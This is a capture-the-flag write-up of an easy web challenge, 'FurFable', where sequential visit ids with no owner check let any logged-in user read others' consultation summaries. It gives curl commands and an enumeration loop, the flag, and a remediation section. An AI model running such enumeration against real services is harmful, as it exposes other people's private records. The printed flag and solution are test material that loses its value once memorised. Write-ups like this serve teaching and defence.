---
title: "HackTheWeb CTF 2026: FurFable (Web, IDOR)"
description: "Consultation summaries served by a sequential id with no owner check."
date: 2026-12-10 16:00:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, idor, broken-access-control]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Broken Access Control (IDOR) |
| **Difficulty** | Easy (100 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{f7563bd5f97112219a4bfb6a08fd933b}` |
| **Solved By** | **0xR3v3ng3r** |

---

![FurFable: overview](/assets/img/posts/hacktheweb/hacktheweb-furfable-01-brief.svg){: .shadow .rounded-10 }


### IDOR on consultation summaries

**Overview.** FurFable is a veterinary telemedicine platform: you take a video consultation and receive a written summary, readable "from a simple link." Briefing: *"It's a little too trusting about which summary that link will open."*

**Reconnaissance.** Access requires an account. I register (the intended mechanic of the challenge), which opens a session, then I locate my list of visits:

```bash
curl -s -c cj -b cj -X POST "$BASE/register" \
  --data-urlencode "email=rev$RANDOM@test.local" --data-urlencode "password=pass123456" \
  --data-urlencode "name=Rev" --data-urlencode "pet_name=Rex" >/dev/null
curl -s -b cj "$BASE/visits" | grep -oE '/visits/[0-9]+'
# /visits/14   (my summary)
```

**Vulnerability analysis.** A summary opens through `/visits/<id>` with a **sequential numeric id**. The route does not check that the visit belongs to the logged-in user: by varying the id, I read other owners' summaries (IDOR).

**Exploitation.** I enumerate the low ids (other users' visits):

```bash
for i in $(seq 1 30); do
  fl=$(curl -s -b cj "$BASE/visits/$i" | grep -oE 'WEBVERSE\{[^}]*\}')
  [ -n "$fl" ] && { echo "visits/$i -> $fl"; break; }
done
# visits/4 -> WEBVERSE{...}
```

**Exploit.** The code above is the full exploit for this challenge (Python standard library only, in the master exploit).

**Flag:** `WEBVERSE{f7563bd5f97112219a4bfb6a08fd933b}`

**The logic behind the flaw.** As with Helper, the application authenticates the user but does not authorize access to the object: the `/visits/<id>` resolver loads the visit by its id alone, without checking the owner. The security "envelope" (you need an account to get in) gives a false sense of protection, while any authenticated user can read everyone else's data. The sequential id makes exploitation immediate: there is nothing to guess, you just count from 1 to N.

**Remediation.** Tie each resource to its owner and check it at access time: `WHERE id = ? AND owner_id = session.user_id`, returning `404` otherwise. Centralize this check so it applies to every route that consumes a visit id. Non-guessable identifiers (UUIDs, or signed tokens with a limited lifetime for shareable links) reduce enumeration, but the server-side authorization check remains the real fix: it is that check, not the opacity of the id, that prevents cross-account access.


![FurFable: exploit run](/assets/img/posts/hacktheweb/hacktheweb-furfable-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **0xR3v3ng3r***
